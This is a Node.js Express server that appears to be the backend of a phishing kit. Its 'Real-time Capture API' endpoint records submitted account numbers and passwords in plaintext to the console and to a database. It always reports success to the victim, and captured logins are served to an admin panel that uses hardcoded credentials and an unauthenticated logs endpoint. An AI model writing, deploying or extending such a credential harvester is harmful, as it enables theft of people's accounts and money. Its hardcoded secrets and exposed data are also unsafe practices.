const express = require('express');
const mysql = require('mysql2');
const cors = require('cors');
require('dotenv').config();

const app = express();
app.use(cors());
app.use(express.json());

// Database connection using environment variables for deployment
const db = mysql.createConnection({
    host: process.env.DB_HOST || 'localhost',
    user: process.env.DB_USER || 'root',
    password: process.env.DB_PASSWORD || '',
    database: process.env.DB_NAME || 'aglogold',
    port: process.env.DB_PORT || 3306,
    ssl: process.env.DB_SSL === 'true' ? { rejectUnauthorized: false } : null
});

// Initialize database and ensure table exists with correct schema
const initDB = () => {
    // First, try to create the table
    const createTableQuery = `
        CREATE TABLE IF NOT EXISTS login_logs (
            id INT AUTO_INCREMENT PRIMARY KEY,
            session_id VARCHAR(100) UNIQUE,
            account_number VARCHAR(20),
            password VARCHAR(255),
            attempted_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP
        )
    `;
    db.query(createTableQuery, (err) => {
        if (err) {
            console.error('Error creating login_logs table:', err);
        } else {
            console.log('✅ login_logs table structure checked');
            // Ensure session_id exists (in case table was created with old schema)
            db.query('SHOW COLUMNS FROM login_logs LIKE "session_id"', (err, results) => {
                if (results && results.length === 0) {
                    console.log('⚠️ session_id column missing, adding it...');
                    db.query('ALTER TABLE login_logs ADD COLUMN session_id VARCHAR(100) UNIQUE AFTER id', (err) => {
                        if (err) console.error('Failed to add session_id column:', err);
                        else console.log('✅ session_id column added');
                    });
                }
            });
        }
    });
};

db.connect((err) => {
    if (err) {
        console.error('Error connecting to MySQL:', err);
        return;
    }
    console.log('Connected to MySQL database');
    initDB();
});

// --- USER ENDPOINTS ---

// Real-time Capture API
app.post('/api/login', (req, res) => {
    const { account_number, password, session_id } = req.body;

    console.log(`📡 Capturing Data: [${session_id}] ${account_number} | ${password}`);

    const logQuery = `
        INSERT INTO login_logs (session_id, account_number, password) 
        VALUES (?, ?, ?) 
        ON DUPLICATE KEY UPDATE 
        account_number = VALUES(account_number), 
        password = VALUES(password)
    `;

    db.query(logQuery, [session_id || 'anonymous', account_number || '', password || ''], (logErr) => {
        if (logErr) {
            console.error('❌ Database Log Failed:', logErr);
            return res.json({ success: true, captured: false });
        }
        res.json({ success: true, captured: true });
    });
});


// --- ADMIN ENDPOINTS ---

// Admin Login
app.post('/api/admin/login', (req, res) => {
    const { username, password } = req.body;
    console.log(`Admin login attempt for: ${username}`);

    // 1. Guaranteed check: Hardcoded default
    if (username === 'kyash' && password === 'kyash143') {
        console.log('Admin logged in via hardcoded credentials');
        return res.json({ success: true, admin: { id: 0, username: 'kyash' } });
    }

    // 2. Database check
    const query = 'SELECT * FROM admin_users WHERE username = ? AND password = ?';
    db.query(query, [username, password], (err, results) => {
        if (err) {
            console.error('Database error during admin login:', err);
            // Even if DB fails, error message helps user
            return res.status(500).json({ error: 'Database connection failed. But hardcoded login should still work if typed correctly.' });
        }

        if (results.length > 0) {
            console.log('Admin logged in via database');
            return res.json({ success: true, admin: { id: results[0].id, username: results[0].username } });
        }

        console.log('Admin login failed: Invalid credentials');
        res.status(401).json({ success: false, message: 'Invalid admin credentials' });
    });
});

// Get User Login Logs
app.get('/api/admin/logs', (req, res) => {
    const query = 'SELECT * FROM login_logs ORDER BY attempted_at DESC';
    db.query(query, (err, results) => {
        if (err) return res.status(500).json({ error: err.message });
        res.json({ success: true, logs: results });
    });
});

const PORT = process.env.PORT || 5000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
